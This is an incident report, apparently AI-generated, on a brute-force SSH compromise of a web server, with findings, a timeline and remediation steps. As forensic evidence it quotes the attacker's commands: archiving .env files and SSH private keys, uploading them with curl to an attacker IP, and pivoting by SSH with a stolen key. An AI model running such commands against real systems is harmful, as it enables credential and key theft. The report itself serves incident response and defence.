All 7 claims accepted. Here is the final report.

---

# Incident Report — web01 Compromise

## Executive Summary

The Ubuntu web server `web01` was compromised on **April 13, 2026 at 02:13 UTC** via an SSH password brute-force attack against the `deploy` service account. The attacker exfiltrated application secrets, configuration files, and SSH private keys, then attempted lateral movement to an internal host. No persistence was installed.

---

## Findings

### 1. Initial Access: SSH Brute Force (CONFIRMED — independently verified)

**Attacker IP:** `198.51.100.147`

46 failed SSH password attempts against the `deploy` account occurred between 02:11:00 and 02:13:15, at exact 3-second intervals — clearly automated tooling (e.g., Hydra, Medusa). The password was cracked on attempt 47 at **02:13:22** (auth.log line 271).

**Confidence: HIGH.** Both the brute force and the successful login are independently verified against raw auth.log evidence. The 3-second cadence and 2 AM timing rule out a human typing passwords.

### 2. Data Exfiltration (CONFIRMED — cited from bash_history lines 14–21)

After gaining access, the attacker:

1. **Recon** — ran `id`, `uname -a`, `cat /etc/passwd` to fingerprint the system
2. **Staged data** — created a hidden tarball: `tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh`
3. **Exfiltrated** — uploaded the archive to their own server: `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u`
4. **Cleaned up** — deleted the staging file: `rm -f /tmp/.c.tgz`

**What was stolen:**
- `/var/www/shop/.env` — Laravel environment file, almost certainly containing database credentials, API keys, and application secrets
- `/var/www/shop/config/` — full application configuration directory
- `/home/deploy/.ssh/` — SSH private keys (ed25519), enabling access to any host the deploy account can reach

**Confidence: HIGH.** The commands are explicitly recorded in deploy's bash_history. The hidden filename (`.c.tgz`) and the `-s` (silent) flag on curl show deliberate anti-detection tradecraft.

### 3. Lateral Movement Attempt (CONFIRMED — cited from bash_history line 23)

The attacker used the stolen SSH key to reach another internal host:

```
ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'
```

**Confidence: HIGH** that the attempt was made. Whether it succeeded cannot be determined from web01's logs alone — `10.20.0.31`'s auth.log must be examined.

### 4. No Persistence Installed (CONFIRMED — verified across 4 categories)

The filesystem scan found no backdoor accounts, rogue cron jobs, modified SSH authorized_keys, or malicious systemd units. The attacker's goal was data theft and pivot, not maintaining access to web01.

**Confidence: HIGH**, limited by evidence scope. We only have `/etc`, `/home`, and `/var/log` from the filesystem — a full disk image could reveal persistence in directories not captured.

### 5. Legitimate Activity Baseline (CONFIRMED — cited)

All 31 other successful logins were via public key from three internal IPs (`10.20.0.14`, `10.20.0.22`, `10.20.0.37`) by users `alice`, `bob`, and `deploy`. Alice's sudo commands (4 total: `apt-get update`, `tail nginx error.log`) and bash history are routine sysadmin work. The background scanner noise (15 single-attempt IPs probing `admin`, `oracle`, `ubuntu`, `test`, `user`) is typical internet-facing SSH.

---

## Attack Timeline

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Brute force begins — 198.51.100.147 targets `deploy` |
| 02:13:15 | 46th failed attempt |
| 02:13:22 | Password cracked — attacker logs in as `deploy` |
| ~02:13–02:15 | Recon: `id`, `uname -a`, `cat /etc/passwd` |
| ~02:15–02:17 | Data staging: tar of .env, config/, .ssh/ into /tmp/.c.tgz |
| ~02:17 | Exfil: curl upload to 198.51.100.147:8000 |
| ~02:17 | Cleanup: rm -f /tmp/.c.tgz |
| ~02:18 | Lateral movement attempt to 10.20.0.31 |
| ~02:18 | Session ends |

---

## Immediate Recommendations

1. **Rotate all secrets** in `/var/www/shop/.env` — database passwords, API keys, encryption keys
2. **Revoke and regenerate** deploy's SSH keypair on all hosts it touches
3. **Investigate 10.20.0.31** — check its auth.log for a successful deploy login from web01's IP
4. **Disable SSH password authentication** — all legitimate users already use public keys
5. **Deploy fail2ban** or rate-limiting on SSH to block future brute-force attempts
6. **Assess the deploy account's password** — 46 guesses is very few; the password was likely weak or in a common wordlist